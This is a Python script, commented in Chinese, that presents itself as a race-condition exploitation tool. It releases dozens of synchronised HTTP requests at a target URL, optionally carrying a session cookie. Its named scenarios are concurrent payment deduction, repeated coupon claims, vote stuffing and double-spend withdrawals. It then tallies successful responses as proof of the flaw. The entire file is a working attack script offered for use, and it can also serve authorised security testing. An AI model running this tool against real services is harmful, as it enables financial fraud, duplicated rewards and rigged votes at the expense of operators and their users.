#!/usr/bin/env python3
"""race_condition.py — 多线程竞态条件利用工具（yueluo-boost）
用法: python3 race_condition.py <URL> <请求体文件或JSON> [-n 30] [-H "Cookie: session=xxx"] [-m payment|coupon|vote|withdraw|custom]
场景: 支付(并发扣款) / 优惠券(并发领取) / 投票(并发刷票) / 提现(并发双花) / 任意(通用竞态)"""
import threading, time, sys, json, os
sys.stdout.reconfigure(encoding='utf-8')

def parse_args():
    import argparse
    p = argparse.ArgumentParser()
    p.add_argument('url', help='目标URL')
    p.add_argument('--data', help='请求体(JSON或raw)', default='{}')
    p.add_argument('-n', type=int, default=30, help='并发线程数(默认30)')
    p.add_argument('-H', action='append', help='自定义头 (可多次)')
    p.add_argument('-m', '--mode', default='custom', help='场景模式')
    p.add_argument('--method', default='POST', help='HTTP方法')
    p.add_argument('--delay', type=float, default=0, help='统一发射前的等待秒数')
    return p.parse_args()

args = parse_args()

import urllib.request, urllib.error

results = []
lock = threading.Lock()
barrier = threading.Barrier(args.n)

def send(idx):
    barrier.wait()  # 所有线程同步等待，然后同时发射
    req = urllib.request.Request(args.url, method=args.method)
    for h in (args.H or []):
        k, v = h.split(':', 1)
        req.add_header(k.strip(), v.strip())
    req.add_header('Content-Type', 'application/json')
    if args.data:
        req.data = args.data.encode()
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            body = resp.read().decode('utf-8', 'replace')[:500]
            code = resp.status
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', 'replace')[:200]
        code = e.code
    except Exception as e:
        body = str(e)[:100]; code = 'ERR'
    with lock:
        results.append({'idx': idx, 'status': code, 'body': body})

print(f'[*] 目标: {args.url}')
print(f'[*] 并发: {args.n} 线程 | 模式: {args.mode} | 方法: {args.method}')
print(f'[*] 同步发射（Barrier {args.n} 线程）...')
threads = [threading.Thread(target=send, args=(i,)) for i in range(args.n)]
for t in threads: t.start()
for t in threads: t.join()

# 结果统计
codes = {}
for r in results:
    codes.setdefault(str(r['status']), []).append(r)

print(f'\n[结果] {len(results)} 响应')
for code, rs in sorted(codes.items()):
    bodies = set(r['body'][:100] for r in rs)
    print(f'  {code}: {len(rs)}次')
    for b in list(bodies)[:3]:
        print(f'    {b}')

success = sum(1 for r in results if str(r['status']).startswith('2'))
errors = sum(1 for r in results if str(r['status']) == 'ERR')
print(f'\n[分析] 2xx={success}/{len(results)} | ERR={errors}')
if success > 1 and args.mode in ('payment', 'coupon', 'withdraw', 'vote'):
    print(f'  [!] 竞态确认: {args.mode} 场景 {success} 个成功响应 > 1 = 竞态漏洞实证')
elif errors > len(results) * 0.5:
    print(f'  [!] 超过半数请求出错，检查网络/参数')
